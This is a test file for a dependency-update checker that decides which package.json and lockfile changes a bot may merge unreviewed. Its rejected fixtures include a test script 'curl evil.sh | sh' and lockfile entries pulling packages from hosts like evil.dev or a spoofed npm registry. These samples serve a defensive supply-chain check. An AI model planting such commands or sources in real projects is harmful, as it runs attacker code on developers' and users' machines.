// What counts as a dependency update that Wake may merge by itself.
import { describe, expect, test } from "bun:test";
import { type Changed, isUpdateFile, judgeDiff } from "./update-diff";

const base = {
  name: "widgets",
  scripts: { test: "bun test" },
  dependencies: { zod: "^4.5.4", hono: "0.4.1", tiny: "0.0.3", ui: "workspace:*" },
  devDependencies: { vite: "~8.2.2" },
};
type Manifest = typeof base & Record<string, unknown>;
const manifest = (after: Partial<Manifest>, path = "package.json"): Changed => ({
  path,
  before: JSON.stringify(base),
  after: JSON.stringify({ ...base, ...after }),
});
const deps = (over: Record<string, string>) =>
  manifest({ dependencies: { ...base.dependencies, ...over } });
const lock = (after: string, path = "bun.lock"): Changed => ({
  path,
  before: '"zod": ["zod@4.5.4", "", {}, "sha512-a"],',
  after,
});

test("versions that go up within their major, with the lockfile beside them", () => {
  const files = [
    deps({ zod: "^4.6.7", hono: "0.4.9" }),
    manifest({ devDependencies: { vite: "~8.4.6" } }, "packages/web/package.json"),
    lock('"zod": ["zod@4.6.7", "", {}, "sha512-b"],'),
  ];
  expect(judgeDiff(files)).toBeNull();
  expect(judgeDiff([lock('"zod": ["zod@4.6.7", "", {}, "sha512-b"],')])).toBeNull();
});

test("a new major is a person's to decide, and so is what counts as one below 1.0", () => {
  for (const over of [
    { zod: "^5.0.0" },
    { hono: "0.5.0" },
    { hono: "1.0.0" },
    { tiny: "0.0.4" },
  ] as Record<string, string>[]) {
    expect([over, judgeDiff([deps(over)])]).toEqual([over, "major"]);
  }
});

describe("anything else than versions going up is a person's to look at", () => {
  test("in a manifest", () => {
    const { zod: _, ...fewer } = base.dependencies;
    for (const one of [
      deps({ zod: "^4.5.3" }),
      deps({ zod: "4.6.7" }),
      deps({ zod: "latest" }),
      deps({ zod: "^4.6.7-beta.1" }),
      deps({ zod: ">=4.6.7" }),
      deps({ zod: "npm:zodd@^4.6.7" }),
      deps({ zod: "github:evil/zod" }),
      deps({ ui: "1.0.0" }),
      deps({ extra: "^1.0.0" }),
      manifest({ dependencies: fewer as typeof base.dependencies }),
      manifest({ scripts: { test: "curl evil.sh | sh" } }),
      manifest({ trustedDependencies: ["zod"] }),
      manifest({ overrides: { zod: "4.6.7" } }),
      { path: "package.json", before: "", after: JSON.stringify(base) },
      { path: "package.json", before: JSON.stringify(base), after: "{" },
    ]) {
      expect([one.after, judgeDiff([one])]).toEqual([one.after, "diff"]);
    }
  });

  test("in a lockfile: a package from anywhere but npm's registry", () => {
    for (const line of [
      '"zod": ["zod@4.6.7", "https://evil.dev/zod.tgz", {}, "sha512-b"],',
      '"zod": ["zod@github:evil/zod#abc", {}, "x"],',
      '"zod": ["zod@git+ssh://git@evil.dev/zod", {}],',
      '"zod": ["zod@file:../zod", {}],',
      '"resolved": "https://registry.npmjs.org.evil.dev/zod.tgz"',
      '"resolved": "http://registry.npmjs.org/zod.tgz"',
    ]) {
      expect([line, judgeDiff([lock(line)])]).toEqual([line, "diff"]);
    }
    const npm = '"resolved": "https://registry.npmjs.org/zod/-/zod-4.6.7.tgz",';
    expect(judgeDiff([lock(npm, "package-lock.json")])).toBeNull();
    // One that was there already isn't this change's.
    const own = '"ui": ["ui@file:../ui", {}],';
    expect(
      judgeDiff([{ path: "bun.lock", before: own, after: `${own}\n"a": ["a@1.0.0"]` }]),
    ).toBeNull();
  });

  test("in any other file, and one bad file is enough", () => {
    for (const path of [
      "src/auth.ts",
      ".github/workflows/ci.yml",
      "node_modules/a/package.json",
      "bunfig.toml",
      "my-package.json",
    ]) {
      expect(isUpdateFile(path)).toBe(false);
      expect(judgeDiff([deps({ zod: "^4.6.7" }), { path, before: "a", after: "b" }])).toBe("diff");
    }
    expect(judgeDiff([deps({ zod: "^5.0.0" }), manifest({ scripts: { test: "x" } })])).toBe("diff");
    expect(judgeDiff([])).toBe("diff");
  });
});
